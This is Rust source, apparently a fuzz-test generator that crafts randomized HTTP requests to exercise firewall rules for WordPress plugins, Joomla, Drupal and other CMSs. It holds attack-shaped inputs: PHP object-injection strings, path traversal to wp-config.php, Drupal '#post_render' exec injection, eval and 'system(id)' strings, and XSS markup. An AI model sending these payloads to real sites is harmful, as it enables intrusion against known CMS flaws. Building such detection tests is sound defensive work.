    let mut r = req(g, &["POST"], uri);
    let mut all: Vec<Part> = vec![("form_key", None, b"a".to_vec())];
    for _ in 0..1 + g.next(2) {
        let name = mostly(g, &["sess_abc", "a/b\\Sess_1", "sess\u{3b1}x", "SESS_", "sess x"], &["a.txt", "sess", "sess-1", "xsess_a", "sess_a/b.txt", "sess.a", ""]);
        let name = if id == 10041 && g.next(3) > 0 { "a.txt" } else { name };
        let v = mostly(g, &["_sessionBlahBlah|O:12:\"Foo\\Bar\":0:{}", "a|C:+3:\"abc\"", "o%3A3%3a%22x"], &["a|s:1:\"b\"", "O:3:'a'", "O:+:\"", "o%3a+3%3a%22", "O::\"", "O%3A3%3a\""]);
        all.push(("custom_attributes[a]", (g.next(8) > 0).then_some(name), v.into()));
    }
    multipart(g, &mut r, &all);
    if g.next(8) == 0 {
        r.body.clear();
    }
    if g.next(12) == 0 {
        r.is = [Body::Later, Body::Unread][g.next(2)];
        r.body.clear();
    }
    r
}

/// Joomla's own update.
fn updates(g: &Gen) -> Req {
    let mut r = req(g, &["POST"], pick(g, &["/index.php", "/index.php", "/sub/index.php", "/Index.php", "/index.php/a"]));
    r.query = pick(g, &["jautoupdate=1", "jautoupdate=1", "jautoupdate=0", "jautoupdate=1&jautoupdate=0", "jautoupdate=", "jautoupdate=1&x=1", "a=1"]).into();
    let of = [
        "O:13:\"ZIPExtraction\":1:{s:1:\"a\";O:8:\"stdClass\":0:{}}", "O:13:\"ZIPExtraction\":0:{}", "O:8:\"stdClass\":0:{}", "O:3:\"foo\":0:{}",
        "O:13:\"ZIPExtraction\":1:{i:0;O:3:\"foo\":0:{}}", "O:13:\"ZIPExtraction\":1:{i:0;R:1;}", "O:14:\"ZIPExtraction\":0:{}", "O:+8:\"stdClass\":0:{}",
        "O:13:\"ZIPExtraction\":1:{E:1:\"a\"}", "a:0:{}",
    ];
    let instance = base64(pick(g, &of).as_bytes());
    let mut all = vec![f("password", pick(g, &["abc", "abc", "Tzo4OiJzdGRDbGFzcyI6MDp7fQ==", "O:8:\"a\"", ""])), (b"instance".to_vec(), instance)];
    all.push(f("task", mostly(g, &["startExtract", "stepExtract", "finalizeUpdate"], &["startextract", "x", ""])));
    match g.next(10) {
        0 => all.push(f("extra", "1")),
        1 => all.push(f("password", "x")),
        2 => _ = all.pop(),
        _ => {}
    }
    r.body = pairs(g, &all);
    r.headers.push(("Content-Type", pick(g, &[FORM, FORM, FORM, "text/plain"]).into()));
    let n = if g.next(8) == 0 { r.body.len() + 1 } else { r.body.len() };
    r.headers.push(("Content-Length", n.to_string().into()));
    if g.next(16) == 0 {
        r.headers.push(("Content-Length", n.to_string().into()));
    }
    r
}

fn admin(g: &Gen) -> Req {
    const SCREENS: [&str; 22] = [
        "user-new.php", "users.php", "user-edit.php", "profile.php", "site-users.php", "options.php", "update.php", "plugins.php", "theme-editor.php",
        "plugin-editor.php", "admin-ajax.php", "options-general.php", "plugin-install.php", "theme-install.php", "post.php", "", "themes.php", "index.php",
        "authorize-application.php", "edit.php", "foo", "User-New.php",
    ];
    let screen = pick(g, &SCREENS);
    let mut r;
    let mut all = Vec::new();
    if g.next(3) == 0 {
        // a REST route
        let route = pick(g, &["/wp/v2/users", "/wp/v2/users/", "/wp/v2/users/12", "/wp/v2/users/me", "/wp/v2/users/me/", "/wp/v2/users/1/application-passwords",
            "/wp/v2/users/me/application-passwords", "/wp/v2/plugins", "/wp/v2/plugins/a/b", "/wp/v2/posts", "/wp/v2/users/x", "/WP/v2/Users", "/wp/v2/pluginsx",
            "/wp/v2/users//application-passwords", "/wp/v2/users\n", "\\wp/v2/users"]);
        let by_field = g.next(3) == 0;
        r = req(g, &["POST", "POST", "PUT", "DELETE", "GET"], &if by_field { "/".to_string() } else { format!("{}{}", pick(g, &["/wp-json", "/a/wp-json", "/WP-JSON", "/wp-json/"]), route) });
        if by_field {
            all.push(f(pick(g, &["rest_route", "rest_route", "rest.route", "route"]), route));
        }
        if g.next(6) == 0 {
            r.headers.push(("X-HTTP-Method-Override", pick(g, &["PUT", "delete", "GET", ""]).into()));
        }
        if g.next(8) == 0 {
            all.push(f("_method", pick(g, &["PUT", "delete", "GET"])));
        }
        if g.next(3) == 0 {
            all.push(f(pick(g, &["email", "password", "roles[]", "username", "name", "myemail"]), "x"));
        }
    } else {
        let of = pick(g, &["/wp-admin/", "/wp-admin/", "/wp-admin/", "/wp-admin/network/", "/wp-admin/user/", "/b/wp-admin/", "/WP-Admin/", "/wp-admin"]);
        let end = pick(g, &["", "", "", "", "", "/x", "/a.php", "x"]);
        r = req(g, &["POST", "POST", "GET"], &format!("{of}{screen}{end}"));
        let own = match screen {
            "users.php" => &["promote", "dodelete", "doremove"][..],
            "user-new.php" => &["adduser", "createuser"],
            "site-users.php" => &["newuser", "adduser", "promote", "remove"],
            "update.php" => &["upload-plugin", "upload-theme", "install-plugin", "install-theme", "activate-plugin"],
            "plugins.php" => &["activate", "activate-selected"],
            "admin-ajax.php" => &["edit-theme-plugin-file", "install-plugin", "activate-plugin"],
            _ => &[],
        };
        if !own.is_empty() && g.next(3) > 0 {
            all.push(f("action", pick(g, own)));
        } else if g.next(3) > 0 {
            all.push(f("action", pick(g, &["promote", "dodelete", "doremove", "adduser", "createuser", "newuser", "remove", "upload-plugin", "upload-theme", "install-plugin",
                "install-theme", "activate-plugin", "activate", "activate-selected", "edit-theme-plugin-file", "update", "Promote", "\ractivate", "upgrade-plugin", ""])));
        }
        if g.next(6) == 0 {
            all.push(f(pick(g, &["changeit", "changeit2", "tab", "option_page"]), pick(g, &["1", "plugin-information", "general", "General", "x"])));
        }
        if screen == "options.php" && g.next(2) == 0 {
            all.push(f("option_page", mostly(g, &["general"], &["reading", "GENERAL"])));
        }
        if screen == "plugin-install.php" && g.next(2) == 0 {
            all.push(f("tab", "plugin-information"));
        }
    }
    let post = !r.method.eq_ignore_ascii_case("GET") && !r.method.eq_ignore_ascii_case("HEAD");
    fill(g, &mut r, all);
    if post && g.next(8) == 0 {
        r.body = pick(g, &["{\"email\":\"a@b\"}", "{\"password\" :1}", "{\"email\"}", "email=1", "{\"slug\":\"plugin\"}", "xemail=1", "&roles[]=a"]).into();
        r.headers.retain(|h| h.0 != "Content-Type");
        r.headers.push(("Content-Type", "application/json".into()));
    }
    if g.next(12) > 0 {
        r.headers.push(("Cookie", LOGIN.into()));
    }
    if g.next(3) > 0 {
        let v = pick(g, &["document", "document", "empty", "iframe", "image", "script", "frame", "object", "embed", "", "Empty"]);
        r.headers.push(("Sec-Fetch-Dest", v.into()));
    }
    if g.next(3) > 0 {
        r.headers.push(("Sec-Fetch-Site", pick(g, &["same-origin", "same-origin", "cross-site", "same-site", "none", "Cross-Site"]).into()));
    }
    if g.next(3) > 0 {
        r.headers.push(("Sec-Fetch-Mode", pick(g, &["navigate", "navigate", "cors", "no-cors"]).into()));
    }
    if g.next(3) == 0 {
        r.headers.push(("Sec-Fetch-User", pick(g, &["?1", "?1", ""]).into()));
    }
    if g.next(10) == 0 {
        r.headers.push(("Sec-Purpose", pick(g, &["prefetch", "prefetch;prerender", "x"]).into()));
    }
    if g.next(4) > 0 {
        let host = pick(g, &["example.gr", "example.gr", "example.gr", "EXAMPLE.gr", "example.gr:443", "example.gr.", "u:p@example.gr", "other.gr", "", "[::1]:80"]);
        let at = pick(g, &["", "/", "/?a=1", "/#x", "/wp-admin/", "/page/", "/wp-admin", "?x", "/wp-admin/x?y=/wp-admin/users.php"]);
        let screen = pick(g, &SCREENS);
        let of = pick(g, &["https://", "https://", "https://", "http://", "HTTPS://", "//", "", "app+x://"]);
        let v = match g.next(3) {
            0 => format!("{of}{host}{at}"),
            _ => format!("{of}{host}/wp-admin/{screen}{}", pick(g, &["", "?a=b", "#c", "/x"])),
        };
        r.headers.push(("Referer", v.into()));
    }
    host(g, &mut r);
    r
}

fn host(g: &Gen, r: &mut Req) {
    if g.next(3) == 0 {
        r.headers.push(("Host", pick(g, &["example.gr", "Example.gr:8080", "www.example.gr", "example.gr.", "", "[::1]:80", "gr", "other.gr"]).into()));
    }
}

fn cart(g: &Gen) -> Req {
    let mut r = req(g, &["GET", "GET", "HEAD"], pick(g, &["/", "/shop/"]));
    let name = mostly(g, &["add-to-cart"], &["ADD-TO-CART", "add_to_cart", " add-to-cart", "add-to-cart[]", "xadd-to-cart", "add-to-carts"]);
    let all = vec![f(name, mostly(g, &["12", "x1", "99999"], &["", "abc", "%31"]))];
    fill(g, &mut r, all);
    if g.next(5) == 0 {
        let c = pick(g, &["woocommerce_items_in_cart=1", "a=1; wp_woocommerce_session_ab=1", "a=woocommerce_items_in_cart", LOGIN, "a=1;\tWordpress_logged_in_=1", "x=y", ";"]);
        r.headers.push(("Cookie", c.into()));
    }
    if g.next(4) == 0 {
        r.headers.push(("Sec-Fetch-Site", pick(g, &["same-origin", "same-site", "cross-site", "none", "Same-Origin", "CROSS-site"]).into()));
    }
    if g.next(3) == 0 {
        r.headers.push(("Referer", pick(g, &["https://example.gr/", "https://www.example.gr/a", "https://m.example.gr", "https://other.gr/", "https://xexample.gr/", "https://gr/",
            "example.gr", "", "https:///x", "https://a@/b", "https://example.gr:444/", "android-app://com.google"]).into()));
    }
    if g.next(6) > 0 {
        r.headers.push(("User-Agent", pick(g, &["Mozilla/5.0 Chrome/120", "Mozilla/5.0 Chrome/120", "ClaudeBot/1.0", "Mozilla (compatible; FooBot; x)", "foobot", "CUBOT X50", "Mozilla [Pinterest/iOS]",
            "Pinterest/0.2", "musical_ly_4", "Instagram 1", "[FBAN/x;FBAV/1]", "Mozilla Line/1", "snapchat", "meta-externalagent/1", "a crawler", "foobot)", "bot", "afma-sdk Googlebot", "myindexer", "WP Rocket", ""]).into()));
    }
    host(g, &mut r);
    r
}

fn revslider(g: &Gen) -> Req {
    let mut r = req(g, &["GET", "POST"], "/wp-admin/admin-ajax.php");
    let all = if g.next(2) == 0 {
        vec![f("action", mostly(g, &["revslider_show_image"], &["Revslider_show_image", "revslider_show"])), f("img", mostly(g, &["../wp-config.php", "..\\x", "%2e%2e/x", "..%2fx"], &["a.png", "..", "a/b"]))]
    } else {
        vec![f("action", mostly(g, &["revslider_ajax_action"], &["revslider_x", "REVSLIDER_AJAX_ACTION"])), f("client_action", mostly(g, &["update_plugin"], &["update", "Update_Plugin"]))]
    };
    fill(g, &mut r, all);
    login(g, &mut r, 5);
    r
}

/// Rules 10006 to 10010 and 10013.
fn plugin(g: &Gen, id: u32) -> Req {
    let mut r;
    let all = match id {
        10006 => {
            r = req(g, &["POST"], mostly(g, &["/wp-comments-post.php", "/wp-json/wp/v2/comments", "/x/WP-Comments-Post.php"], &["/wp-comments.php", "/"]));
            if g.next(3) == 0 {
                r.headers.push(("User-Agent", pick(g, &["W3 Total Cache/2", "w3 total cache", "W3 TotalCache", "x W3 Total Cache"]).into()));
            }
            vec![f("comment", mostly(g, &["<!-- mfunc x -->", "mclude", "MFUNC"], &["mfun", "hello", "m func"]))]
        }
        10007 => {
            r = req(g, &["GET", "POST"], mostly(g, &["/wp-json/post-smtp/v1/x", "/wp-admin/admin.php", "/postman_email_log"], &["/wp-json/post-smtp", "/"]));
            r.query = mostly(g, &["page=postman_email_log", "page=postman_view_log", "a=Postman_x_log", "x=postman", "page=postman_email_LOG"], &["postman__log", "postman_e1_log", ""]).into();
            login(g, &mut r, 5);
            return r;
        }
        10008 => {
            r = req(g, &["POST"], mostly(g, &["/wp-admin/admin-ajax.php"], &["/wp-admin/ajax.php", "/WP-ADMIN/Admin-Ajax.php"]));
            if g.next(2) == 0 {
                vec![f("action", mostly(g, &["fusion_form_submit_ajax", "Fusion_Form_Submit_Ajax"], &["fusion_form"])), f("privacy_expiration_action", "delete")]
            } else {
                let code = mostly(g, &["a:system(id)", "phpinfo();x", "<?php x()", "CALL_USER_FUNC", "xxxx<?=1"], &["[{\"a\":1}]", "system", "hello world"]);
                let v = match g.next(8) {
                    0 => code.into(),
                    _ => base64(code.as_bytes()),
                };
                vec![f("action", mostly(g, &["fusion_get_widget_markup"], &["fusion_get_widget"])), (b"render_logics".to_vec(), v)]
            }
        }
        10009 => {
            r = req(g, &["POST"], mostly(g, &["/wp-json/x/v1/kirki-forgot-password", "/KIRKI-forgot-password"], &["/kirki", "/"]));
            vec![f("username", "admin"), f(mostly(g, &["email", "Email"], &["mail"]), "a@b.gr")]
        }
        10010 => {
            r = req(g, &["POST"], pick(g, &["/", "/a"]));
            let name = ["gform_unique_id", "gform_unique_id", "gform_unique_id", "gform_unique_id", "gform_unique_id", "Gform_unique_id"][g.next(6)];
            let v = format!("{}{}", mostly(g, &["../../", "..\\", "%2e%2e/", "..%2f"], &["", "a/", "../"]), mostly(g, &["x.phtml", "x.php", "a.php7", "b.phar", "c.pht", "d.PHP5?"], &["x.jpg", "x.phpx", "x.phtmlz", "x"]));
            let all = vec![(name.into(), v.into())];
            fill(g, &mut r, all);
            let page = ["gf_page=upload", "gf_page=upload", "gf_page=upload", "GF_page=Upload", "a=1&gf_page=upload", "gf_page=x"][g.next(6)];
            r.query = if g.next(3) == 0 { [&r.query[..], b"&", page.as_bytes()].concat() } else { page.into() };
            return r;
        }
        _ => {
            r = req(g, &["GET", "POST"], mostly(g, &["/wp-json/gravitysmtp/v1/tests/mock-data", "/wp-json/gravitysmtp//v1/tests/mock-data", "/"], &["/wp-json/gravitysmtp/v1/tests", "/wp-json/GravitySMTP/v1/tests/mock-data"]));
            r.query = pick(g, &["", "rest_route=/gravitysmtp/v1/tests/mock-data", "rest_route=/gravitysmtp%2fv1/tests/mock-data", "a=1"]).into();
            login(g, &mut r, 5);
            return r;
        }
    };
    fill(g, &mut r, all);
    r
}

fn cut(g: &Gen, r: &mut Req, one_in: usize) {
    let n = r.body.len();
    let l = match g.next(one_in) {
        0 => n + 1 + g.next(9),
        1 => {
            r.headers.push(("Transfer-Encoding", "chunked".into()));
            return;
        }
        2 => {
            r.is = [Body::Later, Body::Unread][g.next(2)];
            r.body.clear();
            [40_000, 32_768, 32_769, 10][g.next(4)]
        }
        _ => n,
    };
    if g.next(12) > 0 {
        r.headers.push(("Content-Length", l.to_string().into()));
    }
}

fn batch(g: &Gen) -> Req {
    let mut r = req(g, &["POST", "POST", "POST", "GET"], "/");
    let route = mostly(g, &["/batch/v1", "/batch/v1/", "batch/v1", "/batch%2fv1", "/BATCH/v1"], &["/acme-batch/v1", "/batch/v12", "/wp/v2/posts", "/batch/v1/x"]);
    let mut all = Vec::new();
    match g.next(3) {
        0 => all.push(f("rest_route", route)),
        1 => r.uri = format!("/wp-json{}{route}", if route.starts_with('/') { "" } else { "/" }).into(),
        _ => r.query = [&b"rest_route="[..], route.as_bytes()].concat(),
    }
    if r.method == "GET" && g.next(2) == 0 {
        match g.next(2) {
            0 => r.headers.push(("X-HTTP-Method-Override", mostly(g, &["POST", "post"], &["PUT", ""]).into())),
            _ => r.query.extend(pick(g, &["&_method=POST", "&_method=post", "&_method=GET", "&_method[]=POST"]).bytes()),
        }
    }
    let path = mostly(g, &["///", "http://", "//:x", "/wp/v2/posts//", "/wp/v2/posts?author_exclude=1) or 1", "/a///b", "/wp/v2/users?author_not_in[0]=a"], &["/wp/v2/posts", "/a?b=///", "/wp/v2/posts?author_exclude=1,2"]);
    if g.next(2) == 0 {
        let name = pick(g, &["requests[0][path]", "requests[0][path]", "Requests[a][path]x", "requests[0][path][]", "requests[0][body][requests][0][path]", " requests[1][path]", "requests[][method]"]);
        all.push(f(name, path));
        let q = r.query.clone();
        fill(g, &mut r, all);
        if !q.is_empty() {
            r.query = if r.query.is_empty() { q } else { [&q[..], b"&", &r.query].concat() };
        }
    } else {
        let sp = pick(g, &["", "", " ", "\n "]);
        let esc = path.replace('/', pick(g, &["/", "\\/", "\\u002f"]));
        let body = match g.next(4) {
            0 => format!("{{\"requests\"{sp}:{sp}[{{\"path\"{sp}:{sp}\"{esc}\"}},{{\"body\":{{\"requests\"{sp}:[]}}}}]}}"),
            1 => format!("{{\"requests\":[{{\"path\"{sp}:\"/a\\\"b\"}},{{\"path\":{sp}\"{esc}\"}}]}}"),
            _ => format!("{{\"requests\":[{{\"method\":\"POST\",\"path\":{sp}\"{esc}\"}}]}}"),
        };
        if !all.is_empty() {
            r.query = pairs(g, &all);
        }
        if r.method != "GET" {
            r.body = body.into();
            r.headers.push(("Content-Type", pick(g, &["application/json", "application/json", "text/plain", FORM]).into()));
        }
    }
    cut(g, &mut r, 9);
    if g.next(4) == 0 {
        r.headers.push(("Cookie", pick(g, &[LOGIN, "a=1;  wordpress_logged_in_ab=1", "wordpress_logged_in_a-b=1", "xwordpress_logged_in_=1", "wordpress_logged_in_=1"]).into()));
        match g.next(3) {
            0 => r.headers.push(("X-WP-Nonce", pick(g, &["abc", ""]).into())),
            1 => r.query.extend(pick(g, &["&_wpnonce=1", "&_wpnonce=", "&x_wpnonce=1"]).bytes()),
            _ => {}
        }
    }
    r
}

fn pagename(g: &Gen) -> Req {
    let mut r = req(g, &["GET", "POST", "POST"], "/");
    let name = mostly(g, &["pagename"], &["pagename[]", " pagename", "PageName", "pagename[a", "page.name", "pagenames", "xpagename"]);
    let v = mostly(g, &["../../x", "..\\x", "%2e%2e/x", "a/../b", "..", "a/..", "%252e%252e/"], &["a..b", "about", "...", "a/.../b", ""]);
    let all = vec![f(name, v)];
    fill(g, &mut r, all);
    if g.next(4) == 0 {
        // parts PHP makes nothing of
        let (nl, q) = (pick(g, &["\r\n", "\n"]), pick(g, &["\"", "'", ""]));
        let name = mostly(g, &["pagename", "pagename", "%70agename", " pagename", "Pagename", "p%61gename", "pagename[x]"], &["pagenam", "xpagename", "pagename.x"]);
        let long = "z".repeat([0, 0, 0, 85 + g.next(8)][g.next(4)]);
        let sp = pick(g, &["", " ", "\t"]);
        let head = pick(g, &["--x", "", "garbage", "--y"]);
        r.method = "POST";
        r.query.clear();
        r.body = format!("{head}{nl}X: {}name{sp}={sp}{q}{name}{long}{q}{}{nl}{}{nl}{v}{nl}", pick(g, &["", "file", ";", " "]), pick(g, &["", ";a", "x"]), pick(g, &["", "", "", "A: b\n", "\r"])).into();
        if g.next(3) == 0 {
            r.body = [&r.body[..], &r.body].concat();
        }
        r.headers = vec![("Content-Type", pick(g, &["multipart/form-data; boundary=x", "multipart/form-data", "x multipart/form-data"]).into())];
    }
    r
}

fn preview(g: &Gen) -> Req {
    let mut r = req(g, &["POST"], "/wp-login.php");
    let mut all = vec![f(mostly(g, &["trp-edit-translation"], &["trp-edit-translation[]", "trp_edit_translation"]), pick(g, &["preview", "", "true"]))];
    match g.next(2) {
        0 => all.push(f("action", mostly(g, &["lostpassword", "retrievepassword", "lost\rpassword"], &["login", "LostPassword", ""]))),
        _ => {
            all.push(f(mostly(g, &["user_login"], &["user"]), "admin"));
            all.push(f(mostly(g, &["wc_reset_password", "woocommerce-lost-password-nonce"], &["wc_reset"]), "true"));
        }
    }
    fill(g, &mut r, all);
    login(g, &mut r, 2);
    r
}

fn strings(g: &Gen) -> Req {
    let mut r = req(g, &["POST", "GET"], "/wp-admin/admin-ajax.php");
    let all = vec![
        f("action", mostly(g, &["trp_get_translations_regular", "trp_get_\rtranslations_regular"], &["trp_get_translations", "TRP_get_translations_regular", "xtrp_get_translations_regular"])),
        f(mostly(g, &["string_ids", "string_ids[]"], &["strings"]), mostly(g, &["[1,2]", "1", "[ 3 ]"], &["[]", "", " [ ] "])),
    ];
    fill(g, &mut r, all);
    login(g, &mut r, 5);
    r
}

const MARKUP: [&str; 22] = [
    "<script>x</script>", "<svg onload=a>", "<img src=x onerror =1", "\" onmouseover=\"x", "\"a\" style=x", "javascript:x", "java&#115;cript:x", "&#x6A;avascript&colon;x", "\"JavaScript\t:x",
    "<a href=javascript:x>", "<iframe-x>", "<frame/>", "<b/onx=>", "<b>", "\"abc\"", "\"a\"b/onx=\"", "data:text/html", "&amp;lt;", "vbscript&#58;", "' onx=1", "<x srcdoc=1>", "java&newline;script:",
];

fn cookies(g: &Gen) -> Req {
    let mut r = req(g, &["GET", "POST"], "/");
    for _ in 0..1 + g.next(5) / 4 {
        let name = mostly(g, &["pys_landing_page", "last_pys_landing_page", "pysTrafficSource", "pys_utm_source", "last_pysTrafficSource", "pys_utm_content"], &["pys_x", "xpys_landing_page", "landing", "utm_source", "pys.landing_page", "PYS_LANDING_PAGE"]);
        let v = pick(g, &MARKUP).as_bytes();
        let v = encoded(g, v);
        let end = pick(g, &["", "", "; b=2"]);
        let c = [pick(g, &["", "a=1; ", "a=1;", ";"]).as_bytes(), name.as_bytes(), b"=", &v, end.as_bytes()].concat();
        r.headers.push(("Cookie", c));
    }
    r
}

fn session(g: &Gen) -> Req {
    let mut r = req(g, &["GET", "POST"], "/a");
    let v = pick(g, &MARKUP);
    match g.next(3) {
        0 => {
            let raw = format!("/{}{}{}", pick(g, &["", "a/", "x?y="]), if g.next(3) == 0 { v.replace(' ', "/") } else { v.to_string() }, pick(g, &["", "?q", "/"]));
            r.raw = Some(raw.into());
        }
        1 => {
            let of = [
                format!("https://{v}"), format!("https://a{}/b", v.replace('/', "")), format!("//{v}/"), format!("{}:80", v), format!("https://x/{v}"), format!("https://u@{v}:80/x"), v.into(), format!("https://a?{v}"),
                format!("x+y://<script>:99999"), format!("<script>:123456"), format!("<svg/onload=1:8"),
            ];
            r.headers.push(("Referer", of[g.next(of.len())].clone().into()));
            if g.next(4) == 0 {
                r.headers.push(("Referer", of[g.next(of.len())].clone().into()));
            }
        }
        _ => {
            let all = vec![f(mostly(g, &["utm_source", "UTM_Medium", "utm_campaign", "utm_term", "utm_content", "utm.source"], &["utm_x", "xutm_source", "utm_source[]"]), v)];
            r.method = "GET";
            fill(g, &mut r, all);
        }
    }
    r
}

fn fabrik(g: &Gen) -> Req {
    let mut r = req(g, &["GET", "POST"], pick(g, &["/", "/", "/component/fabrik/list/1", "/index.php"]));
    let mut all = Vec::new();
    if g.next(3) > 0 {
        all.push(f(pick(g, &["option", "option", " option", "Option"]), mostly(g, &["com_fabrik", " Com_Fabrik", "com_fabrikx"], &["com_content", "com_fab"])));
    }
    let name = mostly(g, &["t___x[eval]", "fabrik___filter[list_1][eval][0]", "a[ eval ]", "x[eval][]", "A[Eval]"], &["eval", "a[evals]", "a[xeval]", "a[eval", "a.eval"]);
    for _ in 0..1 + g.next(4) / 3 {
        all.push(f(name, pick(g, &["1", "0", "", "phpinfo()", "00"])));
    }
    fill(g, &mut r, all);
    r
}

fn drupal(g: &Gen) -> Req {
    let mut r = req(g, &["POST", "POST", "GET", "PATCH", "PUT"], "/user/register");
    let key = mostly(g, &["region_callback", "post_render", "pre_render", "lazy_builder", "access_callback", "Post_Render"], &["type", "markup", "post_renders", "xpost_render"]);
    let hidden = |g: &Gen, s: &str| -> String {
        let one = |c: char| if g.next(6) == 0 { format!("\\u{:04x}", c as u32) } else { c.into() };
        s.chars().map(one).collect()
    };
    let json = {
        let name = format!("#{key}");
        let name = if g.next(3) == 0 { hidden(g, &name) } else { name };
        format!("{{\"a\":{{\"{name}\"{}:[\"x\"]}}}}", pick(g, &["", "", " ", "x"]))
    };
    let all = match g.next(4) {
        0 => vec![f(&format!("{}[{}{key}]{}", pick(g, &["mail", "a[b]", ""]), pick(g, &["#", "#", "#", "", "%23"]), pick(g, &["[]", "", "[0]"])), "exec")],
        1 => vec![f(pick(g, &["destination", "Destination", "dest"]), &format!("a?x[{}{key}]=1", pick(g, &["#", "%23", "%2523"])))],
        2 => {
            let v = match g.next(4) {
                0 => String::from_utf8(encoded(g, json.as_bytes())).unwrap(),
                1 => format!(" {json}"),
                _ => json,
            };
            vec![f(pick(g, &["data", "q[a]"]), &v)]
        }
        _ => {
            r.body = json.into();
            r.headers.push(("Content-Type", pick(g, &["application/json", "application/vnd.api+json", "text/plain", "", FORM, "multipart/form-data; boundary=x", "x/json"]).into()));
            if g.next(6) == 0 {
                r.body = [&b"[\""[..], &vec![b'y'; [2040, 8190, 32700][g.next(3)] + g.next(9)], b"\",", &r.body, b"]"].concat();
            }
            return r;
        }
    };
    fill(g, &mut r, all);
    if g.next(6) == 0 && !r.query.is_empty() {
        r.query.extend(b"&z=");
        r.query.extend(vec![b'y'; 4000 + g.next(100)]);
    }
    r
}

fn beacon(g: &Gen, unseen: bool) -> Req {
    let mut r = req(g, &["POST"], "/wp-admin/admin-ajax.php");
    let origin = mostly(g, &["https://a.gr/x", "https://a.gr:x", "https://a.gr/\"><script>", "x", "https://%3cscript", "https://a b/c", "https://[a]", "http://a%2fb", "https://a@b"],
        &["https://a.gr", "https://a.gr/", "https://a.gr:80", "null", "", "https://[::1]:8", "https://a_b.gr", "https://%C3%A9", "https://%20a"]);
    let font = mostly(g, &["https://fonts.googleapis.com/css?x", "https://fonts.google\\\\apis.com", "//FONTS.googleapis.com", "https://fonts.google%0aapis.com", "https://fonts.\\u0001googleapis.com", "https://fonts.google%0%0aaapis.com"],
        &["https://a.gr/x.woff2", "fonts.googleapis.co", "https://fonts.google apis.com"]);
    let sp = pick(g, &["", "", " ", "\n"]);
    let list = match g.next(6) {
        0 => format!("\"preconnect_external_domain\":{sp}[\"https://b.gr\",\"{origin}\"]"),
        1 => format!("\"preconnect_external_domain\":\"{origin}\""),
        2 => format!("\"preload_fonts\":[\"{font}\"]"),
        3 => format!("\"preload_fonts\":{{\"a\":\"{font}\",\"b\":[\"x\"]}}{sp}"),
        4 => format!("\"lcp\":[{{\"preload_fonts\":\"{font}\"}}],\"pre\\u006coad_fonts\":[1,null,true,-1.5e3,\"{font}\"]"),
        _ => format!("\"preconnect_external_domain\":[],\"preload_fonts\":[\"{font}\"]"),
    };
    let mut json = format!("{{\"lcp\":[{{\"type\":\"img\"}}],{sp}{list}}}");
    if g.next(if unseen { 2 } else { 8 }) == 0 {
        match g.next(7) {
            6 => json = format!("{sp}{}{sp}", pick(g, &["\"preconnect\"", "\"\\u0070reload\"", "\"x\"", "12", "null", "true"])),
            0 => json.push('x'),
            1 => _ = json.pop(),
            2 => json = json.replace('[', "[01,"),
            3 => json = json.replace(":", ":\u{1}"),
            4 => json = format!("{}{json}{}", "[".repeat(510 + g.next(4)), "]".repeat(511)),
            _ => json.truncate(g.next(json.len())),
        }
    }
    let mut all = vec![f("action", mostly(g, &["rocket_beacon"], &["rocket_beacon_x", "ROCKET_beacon", "rocket_bea\rcon"])), f("rocket_beacon_nonce", "ab"), f("url", "https://a.gr/")];
    all.push(f("results", &json));
    if g.next(4) == 0 {
        let n = g.next(all.len());
        all.swap(n, 3);
    }
    if g.next(3) > 0 {
        // nothing else in it, as a browser sends one
        r.method = "POST";
        if g.next(2) == 0 {
            r.body = parts(g, &all);
            r.headers.push(("Content-Type", "multipart/form-data; boundary=x".into()));
        } else {
            r.body = pairs(g, &all);
            r.headers.push(("Content-Type", FORM.into()));
        }
    } else {
        fill(g, &mut r, all);
    }
    let n = r.body.len();
    if g.next(3) == 0 {
        r.body.truncate(n - g.next(n.min(if g.next(2) == 0 { 12 } else { 200 }) + 1));
        r.headers.push(("Content-Length", n.to_string().into()));
    } else {
        cut(g, &mut r, 24);
    }
    r
}

fn sneeit(g: &Gen) -> Req {
    let mut r = req(g, &["POST", "GET"], "/wp-admin/admin-ajax.php");
    let rule = RULES.iter().find(|r| r.0 == 10036).unwrap().1;
    let of = |k: &str| rule.split_once(&format!("\"{k}\": [")).unwrap().1.split_once(']').unwrap().0;
    let l: Vec<&str> = of(if g.next(3) == 0 { "hooks" } else { "functions" }).split(", ").map(|s| s.trim_matches('"')).collect();
    let name = match g.next(6) {
        0 => pick(g, &["__return_true", "systems", "", "sneeit_x", "a\\system"]).to_string(),
        1 => format!("\\{}", pick(g, &l)),
        2 => pick(g, &l).to_uppercase(),
        3 => format!("{}\r", pick(g, &l)),
        _ => pick(g, &l).to_string(),
    };
    let mut all = vec![f("action", mostly(g, &["sneeit_articles_pagination", "sneeit_compact_menu_mega_content"], &["sneeit_x", "Sneeit_articles_pagination"])), f("callback", &name)];
    if g.next(5) == 0 {
        all.push(f("callback", pick(g, &l)));
    }
    if g.next(8) == 0 {
        all.push(f("action", "sneeit_compact_menu_mega_content"));
    }
    fill(g, &mut r, all);
    r
}

fn joomla(g: &Gen) -> Req {
    let path = mostly(g, &["/api/index.php/v1/config", "/a/api/index.php/v1/users", "/api/v1/config/application", "/api/v1/users", "/api/v1/users/1", "/API/v1/users"], &["/api/v1/usersx", "/api/v2/config/", "/api/index.php", "/x/api/v1/users", "/api/v1/config"]);
    let mut r = req(g, &["GET", "POST"], path);
    let name = mostly(g, &["public", "public[]", "PUBLIC", " public", "amp;public"], &["publicx", "xpublic", "pub"]);
    r.query = [pick(g, &["", "", "a=1&", "a=1&amp;", "a=&amp;&amp;"]).as_bytes(), &encoded(g, name.as_bytes()), pick(g, &["=true", "=1", "", "=true&amp;b", "[x]=1"]).as_bytes()].concat();
    r
}

fn maths(g: &Gen) -> Req {
    let on = mostly(g, &["ajax/render/widget_tabbedcontainer_tab_panel", "ajax/render/x", "ajax/renderx/y", "Ajax/Render/z"], &["ajax/render/", "ajax/renderForm", "ajax/api/x", "ajax/render//x"]);
    let mut r = req(g, &["POST", "POST", "GET"], pick(g, &["/", "/index.php"]));
    let mut all = Vec::new();
    match g.next(4) {
        0 | 1 => r.uri = format!("/forum/{}", if g.next(3) == 0 { on.replacen('/', "%2F", 1) } else { on.into() }).into(),
        2 => all.push(f(pick(g, &["routestring", "routestring", "routestring[]", "route"]), on)),
        _ => r.uri = format!("/{on}&{}={}", pick(g, &["pagenum", "x"]), pick(g, &["1^2", "((1).(2)^1)(3)", "1"])).into(),
    }
    let name = pick(g, &["pagenum", "subWidgets[0][config][pagenumber]", "Index", "x", "widgetConfig[code]", "a[from]", "count[]", "b[total", "text"]);
